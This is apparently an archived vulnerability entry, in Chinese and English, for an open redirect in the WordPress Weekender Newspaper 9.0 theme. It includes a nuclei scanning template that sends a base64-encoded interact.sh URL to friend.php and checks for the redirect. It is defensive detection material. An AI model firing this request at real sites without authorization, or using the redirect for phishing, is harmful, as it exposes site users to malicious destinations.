---
title: 'weekender-newspaper-open-redirect: WordPress Weekender Newspaper 9.0 - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Weekender Newspaper
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/weekender-newspaper-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/2jj0g17xb9PUmvj8NydAtAdydYwFG4dyTZvLpiVVq3oNw8u1zSlz2lR3KKATg6DSXl81UtiSK9yBnCiJm85G-meJApga9jGQvGfUt2rROb12Hz-L9RPg3Q
references:
- https://cxsecurity.com/issue/WLB-2020040103
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
- https://www.scribd.com/document/750003702/nykaa
---

# weekender-newspaper-open-redirect: WordPress Weekender Newspaper 9.0 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2jj0g17xb9PUmvj8NydAtAdydYwFG4dyTZvLpiVVq3oNw8u1zSlz2lR3KKATg6DSXl81UtiSK9yBnCiJm85G-meJApga9jGQvGfUt2rROb12Hz-L9RPg3Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Weekender Newspaper
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Weekender Newspaper theme 9.0 contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: weekender-newspaper-open-redirect

info:
  name: WordPress Weekender Newspaper 9.0 - Open Redirect
  author: 0x_Akoko
  severity: medium
  description: WordPress Weekender Newspaper theme 9.0 contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://cxsecurity.com/issue/WLB-2020040103
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: wordpress,wp-plugin,redirect,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/themes/weekender/friend.php?id=aHR0cHM6Ly9pbnRlcmFjdC5zaA=="

    matchers:
      - type: regex
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?://|//)?(?:[a-zA-Z0-9\-_\.@]*)interact\.sh.*$'
        part: header
# digest: 490a004630440220243d286f266007a021bf091f65417aa7020b6b3a004c41043c659bf341a4a7d7022015495e151ec71488414246f0eb82032bf21f92d3d33138b858b1abf01f4f597f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weekender-newspaper-open-redirect-wordpress-weekender-newspaper-9-0-open-redirect.yaml`](../../pocs/2025/2025_weekender-newspaper-open-redirect-wordpress-weekender-newspaper-9-0-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/weekender-newspaper-open-redirect.yaml
- https://cxsecurity.com/issue/WLB-2020040103
- https://github.com/projectdiscovery/nuclei-templates/issues/13698
- https://www.scribd.com/document/750003702/nykaa
